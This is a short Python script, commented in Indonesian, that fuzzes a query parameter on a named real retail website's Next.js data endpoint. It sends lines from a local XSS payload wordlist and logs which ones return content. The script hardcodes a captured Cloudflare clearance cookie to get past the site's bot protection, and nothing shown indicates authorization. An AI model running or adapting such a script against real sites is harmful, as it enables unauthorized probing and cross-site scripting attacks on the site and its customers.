import requests

# Konfigurasi URL dasar
BASE_URL = "https://www.klikindomaret.com/_next/data/z48XasEzZYRKTbXpAgoWY/xpress/category/kebutuhan-rumah.json"

# Header dan cookie dari request asli
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:141.0) Gecko/20100101 Firefox/141.0",
    "Accept": "*/*",
    "Referer": "https://www.klikindomaret.com/",
    "X-Nextjs-Data": "1"
}

COOKIES = {
    "cf_clearance": "Tb8wKUCm5sTtKq1_2QbdwHF_szoy9n23AsCcwsKpgFQ-1754973220-1.2.1.1-2lfE49JNk8HVLC.ykfNGMECEue6AWq1a4WoJHOEjT27kkWE6Wwl07jfhrssgXI1YzfX.tuOqWyxS_5amxtVEVoKlT1jrWkCbggJj.ObuqLdGARmrEPK7G6ik4ViPTGqKG7xszpivOrrToDs0BQd7IyKpxDmEwOhN5WeJzCCncC81vPMrjm89Ot6.CakXeXWYyf0iIgYg84R98ECw2i1keKH7IbLtfsgB_m50KavCzXo"
}

# Fungsi membaca payload dari file
def read_payloads(file_path):
    try:
        with open(file_path, "r", encoding="utf-8") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] File '{file_path}' tidak ditemukan.")
        return []

# Fuzzing
def fuzz_metaKategori(wordlist):
    for payload in wordlist:
        params = {"metaKategori": payload}
        try:
            r = requests.get(BASE_URL, headers=HEADERS, cookies=COOKIES, params=params, timeout=10)
            if r.status_code == 200 and len(r.text) > 100:
                print(f"[OK] {payload} ({len(r.text)} bytes)")
        except requests.RequestException as e:
            print(f"[ERR] {payload} → {e}")

if __name__ == "__main__":
    payloads = read_payloads("C:\\Users\\Darel\\dalfox\\xsspayload3.txt")  # file wordlist di folder yang sama
    if payloads:
        fuzz_metaKategori(payloads)
